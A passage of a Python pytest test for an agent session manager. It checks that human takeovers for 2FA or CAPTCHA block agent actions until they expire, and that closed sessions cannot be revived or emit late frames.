    mgr._drivers["vis_test_1"] = drv
    monkeypatch.setattr(mgr, "_ensure_host_ready", lambda s: None)

    try:
        # 1. Request takeover with 60s TTL:
        tk = mgr.request_human_takeover("vis_test_1", reason="2FA", ttl_s=60.0)
        assert tk["session"]["status"] == "awaiting_human"

        # While unexpired, agent execute_action is blocked:
        with pytest.raises(PermissionError, match="human_takeover_active"):
            mgr.execute_action("vis_test_1", action="wait", args={"ms": 5})

        # Advance clock past expiry -> status check and agent execute_action auto-recover!
        now[0] += 61.0
        recovered = store.get_session("vis_test_1", now=now[0])
        assert recovered is not None and recovered["status"] == "agent_active"
        assert recovered["takeover_expires_at"] is None

        # Also test auto-recovery directly from execute_action without prior get_session:
        mgr.request_human_takeover("vis_test_1", reason="CAPTCHA", ttl_s=30.0)
        now[0] += 35.0
        t0 = time.monotonic()
        act_res = mgr.execute_action("vis_test_1", action="wait", args={"ms": 60})
        elapsed = time.monotonic() - t0
        assert act_res["session"]["status"] == "agent_active"
        assert elapsed >= 0.05  # visual_runtime actually slept for 60ms!

        # 2. Close session, then verify consume_takeover_token AND update_session NEVER resurrect it,
        # and an in-flight execute_action/capture_snapshot finishing after close emits NO late frame!
        events_seen: list[dict] = []
        orig_broadcast = mgr._broadcast_event
        monkeypatch.setattr(mgr, "_broadcast_event", lambda vid, ev: events_seen.append(dict(ev)) or orig_broadcast(vid, ev))

        orig_exec = drv.execute_action

        def close_mid_flight(action, args, **kw):
            out = orig_exec(action, args, **kw)
            # Concurrent close happens right after driver finishes, before manager updates store / broadcasts frame:
            mgr.close_session("vis_test_1", reason="concurrent_close")
            return out

        monkeypatch.setattr(drv, "execute_action", close_mid_flight)
        mgr.execute_action("vis_test_1", action="wait", args={"ms": 0})

        assert store.get_session("vis_test_1")["status"] == "closed"
        event_types = [ev.get("type") for ev in events_seen]
        assert "session.closed" in event_types
        # No "frame" event may appear after "session.closed":
        closed_idx = event_types.index("session.closed")
        assert "frame" not in event_types[closed_idx:]

        with pytest.raises(ValueError, match="closed"):
            store.update_session("vis_test_1", status="agent_active", frame_seq=999, now=now[0])
        assert store.get_session("vis_test_1")["status"] == "closed"

        with pytest.raises(ValueError, match="closed"):
            store.consume_takeover_token("vis_test_1", owner_authenticated=True, new_status="agent_active", now=now[0])
        assert store.get_session("vis_test_1")["status"] == "closed"
    finally:
        drv.stop()
